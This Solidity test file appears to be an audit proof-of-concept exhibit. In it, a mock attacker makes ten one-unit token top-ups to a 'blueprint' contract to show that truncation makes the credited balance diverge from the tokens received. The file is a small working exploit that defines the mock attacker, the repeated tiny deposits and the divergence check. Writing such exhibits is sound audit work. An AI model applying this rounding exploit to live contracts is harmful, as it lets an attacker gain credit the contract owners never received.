// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9010_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address feeCollector = address(0xFEE1);
        blueprint.setFeeCollectionWalletAddress(feeCollector);
        blueprint.addPaymentAddress(address(mockToken));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        mockToken.mint(attacker, 1000);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        for (uint256 i = 0; i < 10; i++) {
            vm.prank(attacker);
            blueprint.userTopUp(address(mockToken), 1);
        }

        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        uint256 received = mockToken.balanceOf(feeCollector);

        // Claim: truncation causes userTopUpMp to diverge from tokens received.
        // If accounting is exact (no truncation), this assertion fails.
        assertTrue(credited != received, "no divergence: accounting is exact");
    }
}
